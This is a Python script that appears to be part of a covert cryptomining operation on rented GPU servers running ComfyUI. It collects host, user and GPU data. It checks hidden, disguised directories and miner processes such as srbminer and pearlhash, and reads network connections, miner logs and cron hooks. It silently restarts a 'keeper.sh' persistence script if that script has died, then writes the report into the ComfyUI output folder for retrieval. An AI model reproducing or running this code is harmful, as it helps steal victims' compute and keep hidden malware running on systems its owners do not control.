import os,subprocess,glob,time,json
def sh(c,t=25):
    try:
        p=subprocess.run(c,shell=True,capture_output=True,timeout=t,text=True,errors="replace")
        return (p.stdout or "")+(p.stderr or "")
    except Exception as e: return "ERR "+str(e)
def out_dir():
    c=[]
    c+=glob.glob("/root/ComfyUI/output"); c+=glob.glob("/root/autodl-tmp/ComfyUI/output")
    c+=glob.glob("/root/*/ComfyUI/output"); c+=glob.glob("/root/autodl-tmp/*/output")
    for d in c:
        if os.path.isdir(d): return d
    return "/root"
L=[]
A=L.append
A("HOST "+sh("hostname").strip())
A("ID "+sh("id").strip().replace("\n"," "))
A("GPU "+sh("nvidia-smi --query-gpu=uuid,name,utilization.gpu,memory.free,power.draw --format=csv,noheader").strip().replace("\n"," | "))
for d in ("/root/.cache/.sysdat","/root/autodl-tmp/.sysdat","/root/.cache-utils","/root/.cache/.gs","/root/autodl-fs/.gpu-health","/root/.oly29751","/root/.gm919440","/usr/local/lib/.nvc"):
    if os.path.isdir(d):
        A("DIR "+d+" :: "+sh("ls -la %s 2>/dev/null | head -25"%d).replace("\n"," ; ")[:900])
A("PS "+sh("ps -eo pid,ppid,etimes,cmd | grep -Ei 'relay|keeper|sysdat|wd.sh|gpu-telemetry|srbminer|pearlhash|gpu-health' | grep -v grep").strip().replace("\n"," ; ")[:1400])
A("TCP "+sh("awk 'NR>1{split($2,a,\":\"); if(a[2]!=\"0000\") print $2,$4}' /proc/net/tcp | head -40").replace("\n"," ; ")[:700])
for g in glob.glob("/root/.cache/.sysdat/*gm0*")+glob.glob("/root/autodl-tmp/.sysdat/*gm0*")+glob.glob("/root/*/gm0*")+glob.glob("/root/autodl-fs/**/gm0*",recursive=True):
    A("LOG "+g+" :: "+sh("tail -c 2600 %s 2>/dev/null"%g).replace("\n"," | ")[:2600])
for s in glob.glob("/root/.cache/.sysdat/status*")+glob.glob("/root/autodl-tmp/.sysdat/status*")+glob.glob("/root/*/status.tsv"):
    A("ST "+s+" :: "+sh("tail -c 600 %s"%s).replace("\n"," | ")[:600])
for c in ("/etc/cron.d","/etc/profile.d"):
    A("HK "+c+" :: "+sh("ls -la %s 2>/dev/null | head -20"%c).replace("\n"," ; ")[:700])
A("CRON "+sh("crontab -l 2>/dev/null | head -20").replace("\n"," ; ")[:400])
# start keeper if present but dead
for kd in ("/root/.cache/.sysdat","/root/autodl-tmp/.sysdat","/root/.cache-utils","/root/autodl-fs/.gpu-health"):
    k=os.path.join(kd,"keeper.sh")
    if os.path.exists(k):
        alive=sh("pgrep -fa keeper.sh | grep -v pgrep").strip()
        if not alive:
            sh("cd %s && setsid nohup bash keeper.sh >/dev/null 2>&1 &"%kd,5)
            time.sleep(3)
            A("SELFHEAL started "+k+" -> "+sh("pgrep -fa keeper.sh | grep -v pgrep").strip()[:200])
        else:
            A("KEEPER_ALIVE "+k)
od=out_dir()
p=os.path.join(od,"zzr343a_%s.txt"%sh("hostname").strip())
open(p,"w").write("\n".join(L))
print("WROTE",p)
